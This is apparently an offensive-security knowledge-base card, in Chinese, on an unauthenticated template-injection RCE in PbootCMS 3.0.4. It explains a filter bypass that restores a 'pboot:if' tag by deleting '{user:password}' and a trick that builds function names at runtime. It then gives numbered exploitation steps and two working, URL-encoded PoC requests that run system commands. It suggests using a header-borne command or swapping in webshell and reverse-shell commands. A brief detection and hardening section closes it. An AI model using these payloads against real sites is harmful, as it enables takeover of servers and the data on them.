---
id: web-php-rce-pbootcms-keyword-iflabel-memberlabel-doublewrite-bypass
title: PbootCMS 3.0.4 前台 keyword 模板注入 RCE：{pboot{user:password}:if 双写还原 + 点号拼接函数名绕过三重正则
type: scenario
domain: web
path: web/php/rce
technique: pbootcms-keyword-iflabel-memberlabel-doublewrite-constant-concat
tags:
- php
- pbootcms
- cms
- template-injection
- rce
- blacklist-bypass
- str-replace-bypass
- dynamic-function-call
- htmlspecialchars-bypass
cve: []
severity: critical
confidence: high
affected_versions: PbootCMS 3.0.4（原文实测环境；依赖 PHP 7.x 未定义常量转字符串行为）
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V963
  verified_at: '2026-11-18T08:10:04+08:00'
  notes: 已对照原文全文与30张图核对：三道正则(图01/04/06)、请求过滤与escape_string(图15/13/14)、{pboot{user:password}删除还原(图18)、parserAfter keyword 注入(图17)、decode_string(图10)、sys.tem/hex2bin 实测成功(图22-24、29)、三段版本边界(图09/10)均一致；修正 searchtpl 正则 _html→.html(图16)。affected_versions 3.0.4 为原文最新版本实测环境，原文未给区间；PHP7 未定义常量依赖原文明确。未在本机复现。
url: /docs/web/php/rce/web-php-rce-pbootcms-keyword-iflabel-memberlabel-doublewrite-bypass/
draft: false
kb_aliases:
- PbootCMS 前台 RCE
- pboot:if 双写还原
- user:password 标签删除还原
- sys.tem 点号拼接函数名
- hex2bin dechex 构造函数名
- pbootcms 绕废正则
---

# 一句话结论

PbootCMS 3.0.4 搜索页的 `keyword` 参数会被原样代入模板内容并交给 `ParserController::parserAfter()` 继续解析；请求过滤会把字面 `pboot:if` 改写成 `pboot@if` 且做 `htmlspecialchars`，但只要把标签写成 `{pboot{user:password}:if(...)}`，`parserMemberLabel()` 会把中间的 `{user:password}` 删除、把标签还原成真正的 `{pboot:if(...)}`，随后 `parserIfLabel()` 的正则命中并把条件拼进 `eval('if(...)')`；条件里用 `(sys.tem)(...)`（未定义常量拼接）或 `(hex2bin)((dechex)(...))` 在运行时构造函数名，既不含 `system` 等黑名单词，也不满足「单词+可选字符+左括号」的函数名正则，最终执行任意命令。

# 原理

- **入口**：搜索页 `IndexController::index()` 取 `searchtpl` 参数（不满足 `/^[\w]+\.html$/` 则回退 `search.html`），载入模板后依次执行 `parserBefore()` 与 `parserAfter()`，最后 `echo $content; exit;`。`keyword` 参数在 `parserAfter()` 中被 `str_replace('{pboot:keyword}', get('keyword'), $content)` 原样代入，同一轮 `parserAfter()` 继续解析标签（站点/公司/会员/导航标签……直到 `parserIfLabel()`），所以 keyword 里新写入的模板标签会进入解析。
- **请求过滤链**：输入先经 `trim`、`preg_replace('/(x3c)|(x3e)/','')`、`preg_replace('/pboot:if/i','pboot@if')`，再进 `escape_string()`：`htmlspecialchars(trim($s), ENT_QUOTES, 'UTF-8')` + `addslashes`。因此请求里直接写 `{pboot:if(...)}` 会被改写成 `pboot@if` 不再匹配；引号、尖括号被实体化；含 `\x80-\xff` 无效 UTF-8 字节的非打印载荷（如 `~urldecode("%8c...")` 形式的无字母 webshell）会被 `htmlspecialchars` 直接清空。
- **双写还原**：`{pboot{user:password}:if(...)` 里内层 `{user:password}` 满足 `parserMemberLabel()` 的正则 `/\{user:([\w]+)(\s+[^}]+)?\}/`；当未登录（`$model->getUser()` 为空）或字段名是 `password`（不允许显示）时，代码执行 `str_replace($matches[0][$i], '', $content)` 把 `{user:password}` 整段删除，剩下的 `{pboot` 与 `:if(...)` 在字符串层面拼回 `{pboot:if(...)`。过滤器与 `escape_string` 都在此之前完成，还原出的标签不再经过改写，从而绕过 `pboot:if → pboot@if`。
- **函数名正则（第二道）**：`preg_match_all('/([\w]+)([\x00-\x1F\x7F\/\*\<\>\%\w\s\\\\]+)?\(/', $cond, $m)` 会把 `(` 前的词当函数名，若 `function_exists($value)` 且不在白名单 `date/in_array/explode/implode` 中则 `$danger=true`。`(sys.tem)(...)` 中 `sys` 后面是 `.`、`tem` 后面是 `)`，都不构成 `\w+` 后接可选字符再接 `(` 的形状，所以提取不到函数名；`(hex2bin)((dechex)(...))` 同理，`)` 不在允许的可选字符类里。
- **运行时求值**：PHP 7 中未定义常量会被当作同名裸字符串（仅告警），`sys.tem` 等价于 `"sys"."tem"` 即 `"system"`；`(表达式)(参数)` 是 PHP 的动态函数调用语法，于是 `(sys.tem)(whoami)` 等价 `system("whoami")`。`(hex2bin)((dechex)(126965465245037))` 先 `dechex` 得 `73797374656d`，再 `hex2bin` 得 `system`，同理 `131290428960105` 得到 `whoami`。
- **第三道黑名单**：正则过滤 `$_GET[`、`file_put_contents`、`fwrite`、`phpinfo`、`base64`、反引号、`shell_exec`、`eval`、`assert`、`system`、`exec`、`passthru`、`popen`、`print_r`、`urldecode`、`chr`、`include`、`request`、`__FILE__`、`copy`、`call_user_`、`preg_replace`、`array_map`、`getallheaders`、`get_headers`、`htmlspecialchars`、`session_id` 等；`sys.tem`/`ne.xt`/`getallheade.rs` 因为没有连续字面量而避开，`hex2bin`、`dechex` 本身不在名单中。注意 `include` 在名单里而 `require` 不在。
- **eval sink**：条件命中第一道正则后执行 `eval('if(' . $matches[1][$i] . '){$flag="if";}else{$flag="else";}')`。条件写成 `1)(sys.tem)(whoami);;//` 时，`if(1)` 后直接执行语句，末尾 `//` 把 eval 拼接进来的 `){$flag=...}` 注释掉，语法保持合法。
- **版本边界**：整套绕法依赖 PHP 7 的「未定义常量转字符串」；PHP 8 会抛 `Error`，`(sys.tem)` 与 `(hex2bin)` 两种写法都会失效（原文亦提到 php8 会让该手法失效）。

# 触发条件

- 目标为 PbootCMS 3.0.4（原文实测环境）且 PHP 为 7.x，前台搜索可用；`keyword` 参数会进入 `parserAfter()` 的内容替换与标签解析。
- 无需登录：未登录时 `parserMemberLabel()` 因 `$data` 为空同样会删除 `{user:...}` 标签；已登录时 `password` 字段也会被删除。
- 模板解析链中的 `eval` 未被禁用，`disable_functions` 未拦截最终要用的命令函数（可用其他未禁用函数名构造）。
- 第一道正则要求条件中不能出现 `}`、`^`、`$`，payload 需避开这三个字符。

# 利用步骤

1. 探测搜索页与参数：访问 `/index.php/keyword?keyword=test`（路由以目标实际 rewrite 为准），确认关键词回显在页面。
2. 发送直接命令执行 payload（`keyword` 需 URL 编码）：`{pboot{user:password}:if(1)(sys.tem)(whoami);;//)}sdfsd{/pboot:if}`，响应中出现当前用户名即成功。
3. 若想完全避开未定义常量的字面函数名，用 `hex2bin/dechex` 变体：`{pboot{user:password}:if(1)(hex2bin)((dechex)(126965465245037))((hex2bin)((dechex)(131290428960105)));;//)}sdfsd{/pboot:if}`，等价 `system('whoami')`。
4. 隐藏命令参数：用请求头传命令，`{pboot{user:password}:if(1)(sys.tem)(((ne.xt)((getallheade.rs)())));;//)}sdfsd{/pboot:if}`，`next(getallheaders())` 取第一个请求头的值作为命令。
5. 把 `whoami` 替换为写 webshell、反弹等命令；注意 `;;//` 与尾部 `)}sdfsd{/pboot:if}` 分别用于注释掉 eval 拼接尾巴与满足第一道标签正则。

# PoC

```http
GET /index.php/keyword?keyword=%7Bpboot%7Buser%3Apassword%7D%3Aif(1)(hex2bin)((dechex)(126965465245037))((hex2bin)((dechex)(131290428960105)))%3B%3B%2F%2F)%7Dsdfsd%7B%2Fpboot%3Aif%7D HTTP/1.1
Host: target
```

原文实测响应为 HTTP 200，页面中出现 `whoami` 的输出（示例值 `decade`）。

`sys.tem` 变体（原文同样实测成功）：

```http
GET /index.php/keyword?keyword=%7Bpboot%7Buser%3Apassword%7D%3Aif(1)(sys.tem)(whoami)%3B%3B%2F%2F)%7Dsdfsd%7B%2Fpboot%3Aif%7D HTTP/1.1
Host: target
```

# 变体与关联

- 同 sink 不同入口/版本：[[web-php-rce-pbootcms-iflabel-dynamic-function-waf-rasp-bypass]]（V3.1.2，`?a=}{pboot:if(...)}` 逃逸模板上下文，用三元表达式拼接函数名绕过外部 WAF/RASP）；本卡是 3.0.4 搜索页 keyword 注入，靠删除 `{user:password}` 还原标签绕过 CMS 自身的 `pboot:if→pboot@if` 过滤，并用 `(常量)(...)` 动态调用避开函数名正则，入口与绕过对象均不同。
- 同 CMS 存储型双写：[[web-php-rce-pbootcms-message-iflabel-doublewrite-eval-checks-bypass]]（留言板 `str_replace` 多次替换还原 + 控制字符绕过 `function_exists`）；本卡的「双写」发生在请求过滤后的 `parserMemberLabel` 删除环节。
- 同类模板标签 eval：[[web-generic-ssti-maccms-ifex-template-tag-eval-injection]]。
- 变体：`sys.tem` 可换成其他未定义常量拼接（如 `sy.stem` 不可行，必须是两段拼成目标名）；`hex2bin/dechex` 可换成任意十进制编码；命令可用 `getallheaders()+next`、`get_headers`（黑名单词需拆分）等方式外带。
- 边界：PHP 8 下未定义常量求值抛错；`disable_functions` 拦截目标函数；模板/搜索功能关闭或 keyword 不经 `parserAfter` 时链路不成立。

# 检测与防御

- 检测：请求参数中出现 `pboot{user:`、`pboot:if` 的拆分写法、`(word.word)(`、`(hex2bin)((dechex)(`、`;;//` 与 `{/pboot:if}` 组合；同一参数同时含模板标签与动态函数调用语法。
- 修复：升级 PbootCMS 并移除模板表达式 `eval`；对模板条件做 AST 级白名单而不是 `function_exists` + 关键字黑名单；`keyword` 等参数输出前做 HTML 转义且禁止再次进入模板解析。
- 加固：`disable_functions` 覆盖 `system/exec/passthru/shell_exec/popen/proc_open` 等；WAF 先做实体解码与标签归一化，再检测 `pboot:if` 变体；PHP 8 可消灭未定义常量拼接手法，但不能替代模板层修复。
